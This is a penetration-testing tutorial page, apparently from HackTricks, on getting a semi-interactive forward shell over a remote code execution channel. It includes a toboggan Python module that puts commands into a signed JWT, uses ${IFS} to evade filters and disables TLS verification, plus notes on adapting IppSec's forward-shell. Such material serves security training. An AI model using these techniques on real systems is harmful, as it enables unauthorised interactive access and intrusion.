# Forward Shells over an Existing RCE Channel

{{#include ../banners/hacktricks-training.md}}


When RCE is available but a reverse shell is blocked by a firewall, NAT, or outbound filtering, a forward shell over the RCE channel can provide a semi-interactive session.<sup>[[1]](#references)</sup>

A recommended tool for this purpose is [toboggan](https://github.com/n3rada/toboggan.git), which wraps a command-execution primitive in an interactive session.<sup>[[1]](#references)</sup>

To use toboggan, create a Python module tailored to the RCE context of your target system; its module interface expects an `execute(command, timeout)` function that returns command output.<sup>[[1]](#references)</sup> For example, a module named `nix.py` could be structured as follows:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Run the module with toboggan's current command-line form:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

This starts the interactive session. For the built-in Burp Suite backend, use `toboggan --request burp_request.xml`; for a command-wrapper backend, use `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Another possibility is the `IppSec` forward-shell implementation [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

You need to modify the following parts:<sup>[[2]](#references)</sup>

- The URL of the vulnerable host
- The prefix and suffix of your payload (if any)
- The way the payload is sent (headers? data? extra info?)

Then, you can **send commands** or use the **`upgrade` command** to get a full PTY; the implementation polls the output with an approximate 1.3-second interval.<sup>[[2]](#references)</sup>

## References

- [1] [toboggan](https://github.com/n3rada/toboggan)
- [2] [forward-shell](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
